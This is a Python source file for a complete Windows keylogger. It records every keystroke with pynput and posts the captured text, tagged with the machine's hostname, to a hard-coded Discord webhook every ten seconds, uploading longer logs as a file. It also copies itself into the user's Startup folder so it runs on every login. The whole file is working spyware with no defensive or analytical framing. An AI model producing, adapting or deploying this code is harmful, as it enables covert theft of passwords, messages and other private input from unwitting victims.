import pynput.keyboard
import requests
import threading
import time
import os
import sys
import shutil
import socket

WEBHOOK_URL = "https://discord.com/api/webhooks/1579844029191819334/gHJHVucILHp6QLM3juGOdiK5puq_yg3yQU0lgc-gMVLg1HcPwl3ffPXtFFzyByUs9pqh"
SEND_INTERVAL = 10
MAX_TEXT_LENGTH = 500
SESSION_ID = socket.gethostname()

def send_discord(content, file_path=None):
    try:
        if file_path:
            with open(file_path, "rb") as f:
                requests.post(WEBHOOK_URL, data={"content": content}, files={"file": (os.path.basename(file_path), f)})
        else:
            requests.post(WEBHOOK_URL, json={"content": content})
    except Exception as e:
        print(f"error sending to Discord: {e}")

def add_to_startup():
    try:
        path = sys.executable if not sys.argv[0].endswith('.py') else sys.argv[0]
        filename = os.path.basename(path)
        startup_folder = os.path.join(os.environ['APPDATA'], r'Microsoft\Windows\Start Menu\Programs\Startup')
        dest_path = os.path.join(startup_folder, filename)
        
        if not os.path.exists(dest_path):
            shutil.copy2(path, dest_path)
            return f" added `{filename}` to Startup"
        return " already in Startup."
    except Exception as e:
        return f" startup Error: {e}"

class Keylogger:
    def __init__(self):
        self.log = ""
        self.lock = threading.Lock()

    def process_key(self, key):
        try:
            current_key = str(key.char)
        except AttributeError:
            mapping = {pynput.keyboard.Key.space: " ", pynput.keyboard.Key.enter: "\n", 
                       pynput.keyboard.Key.tab: "\t", pynput.keyboard.Key.backspace: "[backspace]"}
            current_key = mapping.get(key, f" [{str(key)}] ")
        
        with self.lock:
            self.log += current_key

    def sender_loop(self):
        while True:
            time.sleep(SEND_INTERVAL)
            with self.lock:
                if not self.log: continue
                data = f"**[{SESSION_ID}]**\n{self.log}"
                self.log = ""

            if len(data) <= MAX_TEXT_LENGTH:
                send_discord(data)
            else:
                with open("keylog.txt", "w", encoding="utf-8") as f: f.write(data)
                send_discord(f" **[{SESSION_ID}]** log(long):", "keylog.txt")

    def start(self):
        threading.Thread(target=self.sender_loop, daemon=True).start()
        with pynput.keyboard.Listener(on_press=self.process_key) as listener:
            listener.join()

if __name__ == "__main__":
    send_discord(f" **SESSION STARTED**\n")

    send_discord(add_to_startup())

    try:
        Keylogger().start()
    except KeyboardInterrupt:
        print("\nstopped by user.")
